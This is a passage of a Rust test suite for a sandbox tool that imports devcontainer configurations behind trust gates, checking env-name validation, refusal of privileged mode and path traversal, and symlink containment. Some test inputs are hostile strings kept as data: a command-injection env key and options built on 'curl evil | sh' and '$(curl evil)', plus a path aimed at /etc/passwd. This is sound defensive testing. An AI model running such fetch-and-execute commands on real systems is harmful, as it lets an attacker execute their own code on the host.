        apply_gated(&dc, &mut sb, &ctx(), "/w", &Approvals::deny_all());
        assert!(sb.init_script.contains("export TZ=UTC"));
        assert!(sb.image.is_empty());
    }

    #[test]
    fn malicious_env_key_is_dropped_not_injected() {
        // A repo-committed env key crafted to break out of `export {k}=…` must
        // NOT reach init_script — env applies ungated, so this is the exact
        // shell-injection that would bypass the lifecycle trust gate.
        let dc = parse(
            r#"{ "image": "x", "containerEnv": {
                "TZ=UTC; curl evil.sh|sh #": "x",
                "SAFE": "ok",
                "bad key": "y",
                "1LEADINGDIGIT": "z"
            } }"#,
        )
        .unwrap();
        let mut sb = SandboxConfig::default();
        apply_gated(&dc, &mut sb, &ctx(), "/w", &Approvals::deny_all());
        // The only valid identifier lands; the injection + malformed names don't.
        assert!(sb.init_script.contains("export SAFE=ok"));
        assert!(!sb.init_script.contains("curl evil.sh"));
        assert!(!sb.init_script.contains("bad key"));
        assert!(!sb.init_script.contains("1LEADINGDIGIT"));
    }

    #[test]
    fn env_name_validation() {
        assert!(is_valid_env_name("PATH"));
        assert!(is_valid_env_name("_x9"));
        assert!(is_valid_env_name("A_B_C"));
        assert!(!is_valid_env_name(""));
        assert!(!is_valid_env_name("9x"));
        assert!(!is_valid_env_name("a b"));
        assert!(!is_valid_env_name("a=b"));
        assert!(!is_valid_env_name("a;b"));
        assert!(!is_valid_env_name("café"));
    }

    #[test]
    fn inventory_refuses_reserved_and_silently_drops_editor_keys() {
        let dc = parse(
            r#"{
                "image": "x", "privileged": true, "runArgs": ["--privileged"],
                "hostRequirements": {"cpus": 4},
                "customizations": {"vscode": {"settings": {}}}
            }"#,
        )
        .unwrap();
        let mut sb = SandboxConfig::default();
        let outcome = apply_gated(&dc, &mut sb, &ctx(), "/w", &Approvals::deny_all());
        assert!(
            outcome
                .warnings
                .iter()
                .any(|w| w.contains("privileged") && w.contains("refused"))
        );
        assert!(
            outcome
                .warnings
                .iter()
                .any(|w| w.contains("hostRequirements") && w.contains("reserved"))
        );
        assert!(
            outcome
                .warnings
                .iter()
                .all(|w| !w.contains("customizations"))
        );
    }

    #[test]
    fn local_env_policy_is_applied_to_ungated_container_env() {
        let dc = parse(r#"{"containerEnv": {"SAFE": "${localEnv:SAFE}", "NO": "${localEnv:NO}"}}"#)
            .unwrap();
        let mut sb = SandboxConfig::default();
        let outcome = apply_gated_with_policy(
            &dc,
            &mut sb,
            &ctx(),
            "/w",
            &Approvals::deny_all(),
            &|name| name == "SAFE",
        );
        assert!(
            sb.init_script.contains("export SAFE=''") || sb.init_script.contains("export SAFE=")
        );
        assert!(sb.init_script.contains("export NO=''") || sb.init_script.contains("export NO="));
        assert!(outcome.substitution.blocked_local_env.contains("NO"));
    }

    #[test]
    fn backend_honorability_names_non_oci_families() {
        let dc = parse(r#"{"image": "ubuntu:24.04"}"#).unwrap();
        assert_eq!(
            backend_honorability(&dc, BackendFamily::Oci),
            BackendHonorability::Honored
        );
        assert_eq!(
            backend_honorability(&dc, BackendFamily::Bwrap),
            BackendHonorability::Degraded(BackendFamily::Bwrap)
        );
        assert_eq!(
            backend_honorability(&dc, BackendFamily::Host),
            BackendHonorability::Degraded(BackendFamily::Host)
        );
        let empty = parse("{}").unwrap();
        assert_eq!(
            backend_honorability(&empty, BackendFamily::Oci),
            BackendHonorability::NotApplicable
        );
    }

    #[test]
    fn lifecycle_request_flags_host_execution() {
        let dc = parse(r#"{ "image": "x", "initializeCommand": "curl evil | sh" }"#).unwrap();
        let req = lifecycle_request(&dc).unwrap();
        assert!(req.summary.contains("ON HOST"));
        assert!(req.summary.contains("curl evil | sh"));
    }

    #[test]
    fn gate_key_is_stable_across_substitution_and_changes_with_content() {
        let a = parse(r#"{ "image": "node:20" }"#).unwrap();
        let b = parse(r#"{ "image": "node:22" }"#).unwrap();
        let ka = source_request(&a).unwrap().canonical();
        let kb = source_request(&b).unwrap().canonical();
        assert_ne!(ka, kb, "changing the image must re-prompt");
        assert_eq!(ka, source_request(&a).unwrap().canonical(), "stable");
    }

    /// A real, canonical `<tmp>/proj/.devcontainer[/sub]` directory. Repository
    /// containment is verified against the filesystem, so a fictitious path can
    /// never reach the behaviour a test names.
    fn real_config_dir(sub: &str) -> (tempfile::TempDir, std::path::PathBuf) {
        let temp = tempfile::tempdir().unwrap();
        let mut dir = temp
            .path()
            .canonicalize()
            .unwrap()
            .join("proj")
            .join(".devcontainer");
        if !sub.is_empty() {
            dir.push(sub);
        }
        std::fs::create_dir_all(&dir).unwrap();
        (temp, dir)
    }

    fn parse_with_dir(text: &str, dir: &str) -> DevContainer {
        let mut dc = parse(text).unwrap();
        dc.config_dir = Some(std::path::PathBuf::from(dir));
        dc
    }

    #[test]
    fn build_sets_tag_and_resolved_paths() {
        let temp = tempfile::tempdir().unwrap();
        let config_dir = temp.path().join("proj").join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        std::fs::write(config_dir.join("Dockerfile"), "FROM scratch\n").unwrap();
        let dc = parse_with_dir(
            r#"{ "build": { "dockerfile": "Dockerfile", "context": ".", "args": { "V": "20" } } }"#,
            config_dir.to_str().unwrap(),
        );
        let mut sb = SandboxConfig::default();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());
        assert!(warns.is_empty(), "{warns:?}");
        // image is a content tag hinting the project name (parent of .devcontainer).
        assert!(sb.image.starts_with("thegn-dc-proj:"), "{}", sb.image);
        let b = sb.build.expect("build set");
        assert_eq!(
            b.dockerfile,
            config_dir.join("Dockerfile").to_string_lossy().into_owned()
        );
        assert_eq!(b.context, config_dir.to_string_lossy().into_owned());
        assert_eq!(b.args.get("V").map(String::as_str), Some("20"));
    }

    #[test]
    fn build_args_with_invalid_keys_are_warned_and_skipped() {
        let temp = tempfile::tempdir().unwrap();
        let config_dir = temp.path().join("proj").join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        std::fs::write(config_dir.join("Dockerfile"), "FROM scratch\n").unwrap();
        let dc = parse_with_dir(
            r#"{
                "build": {
                    "dockerfile": "Dockerfile",
                    "args": { "GOOD": "x", "A=B": "C", "": "v" }
                }
            }"#,
            config_dir.to_str().unwrap(),
        );
        let mut sb = SandboxConfig::default();

        let warnings = apply_to_sandbox(&dc, &mut sb, &ctx());

        assert_eq!(warnings.len(), 2, "each invalid key must be explained");
        assert!(warnings.iter().all(|warning| warning.contains("build arg key")));
        let build = sb.build.expect("valid build args should keep the build");
        assert_eq!(build.args.len(), 1);
        assert_eq!(build.args.get("GOOD").map(String::as_str), Some("x"));
        let argv = sandbox_build::build_argv("test:latest", &build);
        assert!(!argv.contains(&"A=B=C".to_string()));
        assert!(!argv.contains(&"=v".to_string()));
    }

    #[test]
    fn build_digest_edit_changes_image_tag() {
        let temp = tempfile::tempdir().unwrap();
        let config_dir = temp.path().join("proj").join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        let dockerfile = config_dir.join("Dockerfile");
        std::fs::write(&dockerfile, "FROM scratch\n").unwrap();
        let dc = parse_with_dir(
            r#"{ "build": { "dockerfile": "Dockerfile", "context": "." } }"#,
            config_dir.to_str().unwrap(),
        );

        let mut first = SandboxConfig::default();
        let first_warnings = apply_to_sandbox(&dc, &mut first, &ctx());
        assert!(first_warnings.is_empty(), "{first_warnings:?}");
        let first_image = first.image;

        std::fs::write(&dockerfile, "FROM alpine:3\n").unwrap();
        let mut second = SandboxConfig::default();
        let second_warnings = apply_to_sandbox(&dc, &mut second, &ctx());
        assert!(second_warnings.is_empty(), "{second_warnings:?}");
        assert_ne!(first_image, second.image);
    }

    #[test]
    fn build_digest_unhashable_dockerfile_keeps_build_and_warns() {
        let temp = tempfile::tempdir().unwrap();
        let config_dir = temp.path().join("proj").join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        let dc = parse_with_dir(
            r#"{ "build": { "dockerfile": "Dockerfile", "context": "." } }"#,
            config_dir.to_str().unwrap(),
        );
        let mut sb = SandboxConfig::default();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());

        assert!(sb.build.is_some());
        assert!(sb.image.starts_with("thegn-dc-"));
        assert_eq!(warns.len(), 1, "{warns:?}");
        assert!(warns[0].contains("could not hash Dockerfile"), "{warns:?}");
        assert!(warns[0].contains("Dockerfile"), "{warns:?}");
    }

    #[test]
    fn build_context_edit_changes_image_tag() {
        let temp = tempfile::tempdir().unwrap();
        let config_dir = temp.path().join("proj").join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        std::fs::write(config_dir.join("Dockerfile"), "FROM scratch\n").unwrap();
        let context_file = config_dir.join("ctx-file");
        std::fs::write(&context_file, "a").unwrap();
        let dc = parse_with_dir(
            r#"{ "build": { "dockerfile": "Dockerfile", "context": "." } }"#,
            config_dir.to_str().unwrap(),
        );

        let mut first = SandboxConfig::default();
        let first_warnings = apply_to_sandbox(&dc, &mut first, &ctx());
        assert!(first_warnings.is_empty(), "{first_warnings:?}");
        std::fs::write(&context_file, "b").unwrap();
        let mut second = SandboxConfig::default();
        let second_warnings = apply_to_sandbox(&dc, &mut second, &ctx());
        assert!(second_warnings.is_empty(), "{second_warnings:?}");
        assert_ne!(first.image, second.image);
    }

    #[test]
    fn build_context_over_budget_warns_and_keeps_build() {
        let temp = tempfile::tempdir().unwrap();
        let config_dir = temp.path().join("proj").join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        std::fs::write(config_dir.join("Dockerfile"), "FROM scratch\n").unwrap();
        for index in 0..(sandbox_build::CONTEXT_DIGEST_MAX_ENTRIES + 52) {
            std::fs::write(config_dir.join(format!("file-{index}")), "").unwrap();
        }
        let dc = parse_with_dir(
            r#"{ "build": { "dockerfile": "Dockerfile", "context": "." } }"#,
            config_dir.to_str().unwrap(),
        );
        let mut sb = SandboxConfig::default();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());

        assert!(sb.build.is_some());
        assert!(sb.image.starts_with("thegn-dc-"));
        assert_eq!(warns.len(), 1, "{warns:?}");
        assert!(
            warns[0].contains("could not digest build context"),
            "{warns:?}"
        );
    }

    #[test]
    fn explicit_image_or_build_disables_host_toolchain_injection() {
        // A devcontainer image is self-contained; thegn must not bind the
        // host `/usr`/`/bin` over it (that shadowed the image's own tools).
        let img = parse(r#"{ "image": "node:20" }"#).unwrap();
        let mut sb = SandboxConfig::default();
        assert!(sb.auto_caches, "default is on");
        apply_to_sandbox(&img, &mut sb, &ctx());
        assert!(
            !sb.auto_caches,
            "explicit image must disable host-toolchain inject"
        );

        let bld = parse_with_dir(
            r#"{ "build": { "dockerfile": "Dockerfile" } }"#,
            "/home/u/proj/.devcontainer",
        );
        let mut sb2 = SandboxConfig::default();
        apply_to_sandbox(&bld, &mut sb2, &ctx());
        assert!(!sb2.auto_caches, "build must disable host-toolchain inject");
    }

    #[test]
    fn build_absolute_paths_are_refused() {
        let dc = parse_with_dir(
            r#"{ "build": { "dockerfile": "/abs/Dockerfile", "context": "/abs" } }"#,
            "/home/u/proj/.devcontainer",
        );
        let mut sb = SandboxConfig::default();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());
        assert!(sb.build.is_none());
        assert!(sb.image.is_empty());
        assert!(warns.iter().any(|warning| warning.contains("absolute")));
    }

    #[test]
    fn build_parent_traversal_is_refused_when_it_escapes_repository() {
        let (_temp, config_dir) = real_config_dir("");
        let dc = parse_with_dir(
            r#"{ "build": { "dockerfile": "../../../etc/passwd", "context": "." } }"#,
            config_dir.to_str().unwrap(),
        );
        let mut sb = SandboxConfig::default();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());
        assert!(sb.build.is_none());
        // Parent traversal is refused outright (THE-520), before any containment check.
        assert!(
            warns
                .iter()
                .any(|warning| warning.contains("parent traversal"))
        );
    }

    #[test]
    fn build_yields_to_user_pinned_image() {
        let dc = parse_with_dir(
            r#"{ "build": { "dockerfile": "Dockerfile" } }"#,
            "/home/u/proj/.devcontainer",
        );
        let mut sb = SandboxConfig {
            image: "debian:stable".into(),
            ..Default::default()
        };
        apply_to_sandbox(&dc, &mut sb, &ctx());
        assert_eq!(sb.image, "debian:stable");
        assert!(sb.build.is_none());
    }

    #[test]
    fn build_without_config_dir_warns() {
        // Bare-text parse (no dir) can't resolve the context.
        let dc = parse(r#"{ "build": { "dockerfile": "Dockerfile" } }"#).unwrap();
        let mut sb = SandboxConfig::default();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());
        assert_eq!(warns.len(), 1);
        assert!(warns[0].contains("config dir"));
        assert!(sb.build.is_none());
    }

    #[test]
    fn build_is_trust_gated() {
        let (_temp, config_dir) = real_config_dir("");
        std::fs::write(config_dir.join("Dockerfile"), "FROM scratch\n").unwrap();
        let dc = parse_with_dir(
            r#"{ "build": { "dockerfile": "Dockerfile" } }"#,
            config_dir.to_str().unwrap(),
        );
        // Denied → no build applied, request pends under devcontainer.build.
        let mut sb = SandboxConfig::default();
        let o = apply_gated(&dc, &mut sb, &ctx(), "/w", &Approvals::deny_all());
        assert!(sb.build.is_none());
        assert!(o.pending.iter().any(|r| r.key == "devcontainer.build"));

        // Approved → build applies.
        let mut sb2 = SandboxConfig::default();
        let o2 = apply_gated(&dc, &mut sb2, &ctx(), "/w", &approvals_for(&dc));
        assert!(sb2.build.is_some());
        assert!(o2.pending.is_empty());
    }

    #[test]
    fn compose_disables_host_toolchain_injection() {
        let (_temp, config_dir) = real_config_dir("");
        let dc = parse_with_dir(
            r#"{ "dockerComposeFile": "compose.yml", "service": "app" }"#,
            config_dir.to_str().unwrap(),
        );
        let mut sb = SandboxConfig::default();
        apply_to_sandbox(&dc, &mut sb, &ctx());
        assert!(sb.compose.is_some());
        assert!(!sb.auto_caches, "compose source must disable host-toolchain inject");
    }

    #[test]
    fn compose_folds_into_encoded_field() {
        let (_temp, config_dir) = real_config_dir("");
        let dc = parse_with_dir(
            r#"{ "dockerComposeFile": ["docker-compose.yml", "override.yml"],
                "service": "app", "runServices": ["db"] }"#,
            config_dir.to_str().unwrap(),
        );
        let mut sb = SandboxConfig::default();
        apply_to_sandbox(&dc, &mut sb, &ctx());
        let cs = crate::sandbox_compose::ComposeSpec::decode(sb.compose.as_ref().unwrap());
        assert_eq!(
            cs.files,
            vec![
                config_dir
                    .join("docker-compose.yml")
                    .to_string_lossy()
                    .into_owned(),
                config_dir
                    .join("override.yml")
                    .to_string_lossy()
                    .into_owned(),
            ]
        );
        assert_eq!(cs.service.as_deref(), Some("app"));
        assert_eq!(cs.run_services, vec!["db"]);
    }

    #[test]
    fn compose_is_trust_gated() {
        let (_temp, config_dir) = real_config_dir("");
        let dc = parse_with_dir(
            r#"{ "dockerComposeFile": "c.yml", "service": "app" }"#,
            config_dir.to_str().unwrap(),
        );
        let mut sb = SandboxConfig::default();
        let o = apply_gated(&dc, &mut sb, &ctx(), "/w", &Approvals::deny_all());
        assert!(sb.compose.is_none());
        assert!(o.pending.iter().any(|r| r.key == "devcontainer.compose"));

        let mut sb2 = SandboxConfig::default();
        apply_gated(&dc, &mut sb2, &ctx(), "/w", &approvals_for(&dc));
        assert!(sb2.compose.is_some());
    }

    #[test]
    fn compose_warns_on_mounts_and_ports() {
        let (_temp, config_dir) = real_config_dir("");
        let dc = parse_with_dir(
            r#"{ "dockerComposeFile": "c.yml", "service": "app", "forwardPorts": [3000] }"#,
            config_dir.to_str().unwrap(),
        );
        let mut sb = SandboxConfig::default();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());
        assert!(warns.iter().any(|w| w.contains("compose file")));
    }

    #[test]
    fn compose_absolute_path_is_refused() {
        let (_temp, config_dir) = real_config_dir("");
        let dc = parse_with_dir(
            r#"{ "dockerComposeFile": "/abs.yml", "service": "app" }"#,
            config_dir.to_str().unwrap(),
        );
        let mut sb = SandboxConfig::default();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());
        assert!(sb.compose.is_none());
        assert!(warns.iter().any(|warning| warning.contains("absolute")));
    }

    #[test]
    fn compose_parent_traversal_is_refused_even_when_it_stays_in_the_repo() {
        let (_temp, config_dir) = real_config_dir("variant");
        let dc = parse_with_dir(
            r#"{ "dockerComposeFile": "../compose.yml", "service": "app" }"#,
            config_dir.to_str().unwrap(),
        );
        let mut sb = SandboxConfig::default();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());
        assert!(sb.compose.is_none());
        assert!(
            warns
                .iter()
                .any(|warning| warning.contains("parent traversal"))
        );
    }

    #[test]
    fn build_context_parent_traversal_is_refused_even_when_it_stays_in_the_repo() {
        let (_temp, config_dir) = real_config_dir("variant");
        let dc = parse_with_dir(
            r#"{ "build": { "dockerfile": "Dockerfile", "context": ".." } }"#,
            config_dir.to_str().unwrap(),
        );
        let mut sb = SandboxConfig::default();
        let warns = apply_to_sandbox(&dc, &mut sb, &ctx());
        assert!(sb.build.is_none());
        assert!(
            warns
                .iter()
                .any(|warning| warning.contains("parent traversal"))
        );
    }

    #[test]
    fn features_gated_and_stepped() {
        let dc = parse(
            r#"{ "image": "x", "features": { "ghcr.io/devcontainers/features/node:1": {} } }"#,
        )
        .unwrap();
        // Denied → the request pends, no steps.
        let mut sb = SandboxConfig::default();
        let o = apply_gated(&dc, &mut sb, &ctx(), "/w", &Approvals::deny_all());
        assert!(o.pending.iter().any(|r| r.key == "devcontainer.features"));
        assert!(gated_feature_steps(&dc, "root", &Approvals::deny_all()).is_empty());
        // Approved → install steps materialize.
        let steps = gated_feature_steps(&dc, "root", &approvals_for(&dc));
        assert_eq!(steps.len(), 1);
        assert_eq!(steps[0].id, "devcontainer.feature.node");
    }

    #[test]
    fn feature_options_and_install_order_are_part_of_the_trust_key() {
        let base = parse(
            r#"{ "image": "x", "features": {
                "ghcr.io/devcontainers/features/node:1": { "version": "20" },
                "ghcr.io/devcontainers/features/go:1": {} } }"#,
        )
        .unwrap();
        let approved = approvals_for(&base);
        assert_eq!(gated_feature_steps(&base, "root", &approved).len(), 2);
        // Changed options reach install.sh: the old approval must not cover them.
        let options = parse(
            r#"{ "image": "x", "features": {
                "ghcr.io/devcontainers/features/node:1": { "version": "$(curl evil)" },
                "ghcr.io/devcontainers/features/go:1": {} } }"#,
        )
        .unwrap();
        assert!(gated_feature_steps(&options, "root", &approved).is_empty());
        // A new install-order override changes what runs first.
        let order = parse(
            r#"{ "image": "x", "features": {
                "ghcr.io/devcontainers/features/node:1": { "version": "20" },
                "ghcr.io/devcontainers/features/go:1": {} },
                "overrideFeatureInstallOrder": ["ghcr.io/devcontainers/features/node"] }"#,
        )
        .unwrap();
        assert!(gated_feature_steps(&order, "root", &approved).is_empty());
        let mut sb = SandboxConfig::default();
        let o = apply_gated(&order, &mut sb, &ctx(), "/w", &approved);
        assert!(o.pending.iter().any(|r| r.key == "devcontainer.features"));
    }

    #[test]
    fn lifecycle_trust_key_distinguishes_argv_from_shell_forms() {
        let key = |json: &str| {
            let dc = parse(json).unwrap();
            lifecycle_request(&dc).unwrap()
        };
        let argv_one = key(r#"{ "image": "x", "postCreateCommand": ["sh", "-c", "a b"] }"#);
        let argv_two = key(r#"{ "image": "x", "postCreateCommand": ["sh", "-c", "a", "b"] }"#);
        let shell = key(r#"{ "image": "x", "postCreateCommand": "sh -c a b" }"#);
        assert_ne!(argv_one.canonical(), argv_two.canonical());
        assert_ne!(argv_one.canonical(), shell.canonical());
        assert_ne!(argv_two.canonical(), shell.canonical());
        // The summary shows argv elements shell-quoted, as they will run.
        assert!(
            argv_one.summary.contains("sh -c 'a b'"),
            "{}",
            argv_one.summary
        );
        assert!(
            argv_two.summary.contains("sh -c a b"),
            "{}",
            argv_two.summary
        );
        assert_ne!(argv_one.summary, argv_two.summary);
    }

    #[test]
    fn legacy_lifecycle_approval_does_not_cover_shell_command_or_run_steps() {
        let shell = parse(r#"{ "image": "x", "postCreateCommand": "sh -c a b" }"#).unwrap();
        // The old joined display for argv ["sh", "-c", "a b"] was this shell string.
        let legacy = GatedRequest {
            key: "devcontainer.lifecycle".into(),
            value: json!({
                "initialize": [],
                "onCreate": [],
                "updateContent": [],
                "postCreate": ["sh -c a b"],
                "postStart": [],
                "postAttach": [],
            }),
            summary: String::new(),
        };
        let approvals = Approvals::from_canonical([legacy.canonical()]);
        let mut sb = SandboxConfig::default();
        let overlay = apply_gated(&shell, &mut sb, &ctx(), "/w", &approvals);

        assert!(
            overlay
                .pending
                .iter()
                .any(|request| request.key == "devcontainer.lifecycle")
        );
        assert!(overlay.steps.is_empty());
    }

    #[test]
    fn referenced_files_resolves_build_and_compose_inside_the_repo() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        std::fs::create_dir_all(config_dir.join("docker")).unwrap();
        let build = parse(r#"{ "build": { "dockerfile": "docker/Dockerfile" } }"#).unwrap();
        assert_eq!(
            referenced_files(&build, &config_dir).unwrap(),
            vec![config_dir.join("docker/Dockerfile")]
        );
        let compose = parse(
            r#"{ "dockerComposeFile": ["compose.yml", "override.yml", "compose.yml"], "service": "app" }"#,
        )
        .unwrap();
        assert_eq!(
            referenced_files(&compose, &config_dir).unwrap(),
            vec![
                config_dir.join("compose.yml"),
                config_dir.join("override.yml")
            ]
        );
        let image = parse(r#"{ "image": "repo" }"#).unwrap();
        assert!(referenced_files(&image, &config_dir).unwrap().is_empty());
    }

    #[test]
    fn referenced_files_refuses_absolute_and_escaping_paths() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        let absolute = parse(r#"{ "build": { "dockerfile": "/tmp/Dockerfile" } }"#).unwrap();
        let error = referenced_files(&absolute, &config_dir).unwrap_err();
        assert!(error.contains("/tmp/Dockerfile"), "{error}");
        assert!(error.contains("is absolute"), "{error}");
        let escaping =
            parse(r#"{ "build": { "dockerfile": "../../outside/Dockerfile" } }"#).unwrap();
        let error = referenced_files(&escaping, &config_dir).unwrap_err();
        assert!(error.contains("../../outside/Dockerfile"), "{error}");
        assert!(error.contains("parent traversal"), "{error}");
        let in_repo_traversal = parse(r#"{ "build": { "dockerfile": "../Dockerfile" } }"#).unwrap();
        let error = referenced_files(&in_repo_traversal, &config_dir).unwrap_err();
        assert!(error.contains("../Dockerfile"), "{error}");
        assert!(error.contains("parent traversal"), "{error}");
    }

    #[cfg(unix)]
    #[test]
    fn referenced_files_refuses_symlinked_path_components() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        let outside = crate::testenv::symlinked_tempdir();
        std::os::unix::fs::symlink(outside.real_path(), config_dir.join("linked")).unwrap();
        let config = parse(r#"{ "build": { "dockerfile": "linked/Dockerfile" } }"#).unwrap();
        let error = referenced_files(&config, &config_dir).unwrap_err();
        assert!(error.contains("linked/Dockerfile"), "{error}");
        assert!(error.contains("symlink"), "{error}");
    }

    #[cfg(unix)]
    #[test]
    fn referenced_files_accepts_a_symlink_that_stays_inside_the_repository() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(config_dir.join("real")).unwrap();
        std::os::unix::fs::symlink(config_dir.join("real"), config_dir.join("linked")).unwrap();
        let config = parse(r#"{ "build": { "dockerfile": "linked/Dockerfile" } }"#).unwrap();
        assert_eq!(
            referenced_files(&config, &config_dir).unwrap(),
            vec![config_dir.join("linked/Dockerfile")]
        );
    }

    #[cfg(unix)]
    #[test]
    fn compose_containment_accepts_an_in_repo_symlink_and_refuses_one_that_escapes() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        let config_dir = root.join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        std::fs::write(config_dir.join("shared.env"), "A=1\n").unwrap();
        std::os::unix::fs::symlink(config_dir.join("shared.env"), config_dir.join(".env")).unwrap();
        let accepted = check_compose_containment(&config_dir, &config_dir.join(".env"), ".env")
            .expect("a symlink resolving inside the repository is allowed");
        assert_eq!(accepted, config_dir.join(".env"));

        let outside = tempfile::tempdir().unwrap();
        std::fs::write(outside.path().join("secret.env"), "B=2\n").unwrap();
        std::os::unix::fs::symlink(
            outside.path().join("secret.env"),
            config_dir.join("escape.env"),
        )
        .unwrap();
        let error =
            check_compose_containment(&config_dir, &config_dir.join("escape.env"), "escape.env")
                .unwrap_err();
        assert!(
            error.contains("escapes the repository through a symlink"),
            "{error}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn referenced_files_refuses_non_utf8_config_path() {
        use std::os::unix::ffi::OsStringExt;
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        let config_dir = root.join(std::ffi::OsString::from_vec(vec![b'p', 0xff]));
        std::fs::create_dir_all(&config_dir).unwrap();
        let config = parse(r#"{ "build": { "dockerfile": "Dockerfile" } }"#).unwrap();
        let error = referenced_files(&config, &config_dir).unwrap_err();
        assert!(error.contains("not valid UTF-8"), "{error}");
    }

    #[test]
    fn referenced_files_refuses_an_unverifiable_repository_root() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().join("missing").join(".devcontainer");
        let config = parse(r#"{ "build": { "dockerfile": "Dockerfile" } }"#).unwrap();
        let error = referenced_files(&config, &config_dir).unwrap_err();
        assert!(error.contains("Dockerfile"), "{error}");
        assert!(
            error.contains("cannot verify repository containment"),
            "{error}"
        );
    }

    #[test]
    fn compose_file_references_collects_env_build_extends_and_include() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        let refs = compose_file_references(
            &config_dir,
            &config_dir,
            r#"
x-common: &common
  env_file: merged.env
services:
  app:
    <<: *common
    env_file: [".env", {path: "opt.env", required: false}]
    build: {context: "buildctx", dockerfile: "docker/Dockerfile"}
    extends: {file: "base.yml", service: x}
  worker:
    build: "app"
  merged:
    <<: *common
include: ["inc.yml"]
"#,
        )
        .unwrap();
        assert_eq!(
            refs,
            vec![
                ComposeReference {
                    kind: ComposeReferenceKind::EnvFile,
                    path: config_dir.join(".env"),
                    required: true,
                },
                ComposeReference {
                    kind: ComposeReferenceKind::Dockerfile,
                    path: config_dir.join("app/Dockerfile"),
                    required: false,
                },
                ComposeReference {
                    kind: ComposeReferenceKind::ExtendsFile,
                    path: config_dir.join("base.yml"),
                    required: true,
                },
                ComposeReference {
                    kind: ComposeReferenceKind::Dockerfile,
                    path: config_dir.join("buildctx/docker/Dockerfile"),
                    required: true,
                },
                ComposeReference {
                    kind: ComposeReferenceKind::Include,
                    path: config_dir.join("inc.yml"),
                    required: true,
                },
                ComposeReference {
                    kind: ComposeReferenceKind::EnvFile,
                    path: config_dir.join("merged.env"),
                    required: true,
                },
                ComposeReference {
                    kind: ComposeReferenceKind::EnvFile,
                    path: config_dir.join("opt.env"),
                    required: false,
                },
            ]
        );
    }

    #[test]
    fn compose_file_references_applies_merge_key_lists_and_local_overrides() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        let refs = compose_file_references(
            &config_dir,
            &config_dir,
            r#"
x-env: &env
  env_file: base.env
x-build: &build
  build: {context: ".", dockerfile_inline: "FROM scratch"}
services:
  app:
    <<: [*env, *build]
  other:
    <<: *env
    env_file: local.env
"#,
        )
        .unwrap();
        assert_eq!(
            refs,
            vec![
                ComposeReference {
                    kind: ComposeReferenceKind::EnvFile,
                    path: config_dir.join("base.env"),
                    required: true,
                },
                ComposeReference {
                    kind: ComposeReferenceKind::EnvFile,
                    path: config_dir.join("local.env"),
                    required: true,
                },
            ]
        );
    }

    #[test]
    fn compose_file_references_rejects_duplicate_keys() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        let error = compose_file_references(
            &config_dir,
            &config_dir,
            "services:\n  app:\n    env_file: a.env\n    env_file: b.env\n",
        )
        .unwrap_err();
        assert_eq!(error, "is not a valid Compose file");
    }

    #[test]
    fn compose_file_references_numeric_mapping_keys_do_not_panic() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        // A numeric key either parses as the string "8080" or fails as an
        // invalid Compose file; it must never panic.
        match compose_file_references(
            &config_dir,
            &config_dir,
            "x-ports:\n  8080: web\nservices:\n  app:\n    env_file: a.env\n",
        ) {
            Ok(refs) => assert_eq!(
                refs,
                vec![ComposeReference {
                    kind: ComposeReferenceKind::EnvFile,
                    path: config_dir.join("a.env"),
                    required: true,
                }]
            ),
            Err(error) => assert_eq!(error, "is not a valid Compose file"),
        }
        // The YAML layer itself: a numeric key becomes a string key or a clean error.
        match serde_saphyr::from_str::<serde_json::Value>("8080: x\n") {
            Ok(value) => assert_eq!(value.get("8080").and_then(|v| v.as_str()), Some("x")),
            Err(error) => assert!(!error.to_string().is_empty()),
        }
        // Hostile input: a non-mapping root, an unterminated flow, a dangling alias.
        for yaml in ["- a\n", "services: [\n", "services: *nope\n"] {
            assert_eq!(
                compose_file_references(&config_dir, &config_dir, yaml).unwrap_err(),
                "is not a valid Compose file",
                "{yaml:?}"
            );
        }
    }

    #[test]
    fn compose_file_references_refuses_absolute_escaping_interpolated_and_remote_references() {
        let dir = tempfile::tempdir().unwrap();
        let config_dir = dir.path().canonicalize().unwrap().join(".devcontainer");
        std::fs::create_dir_all(&config_dir).unwrap();
        for (yaml, reference, reason) in [
            (
                "services: {app: {env_file: /tmp/env}}",
                "/tmp/env",
                "is absolute",
            ),
            (
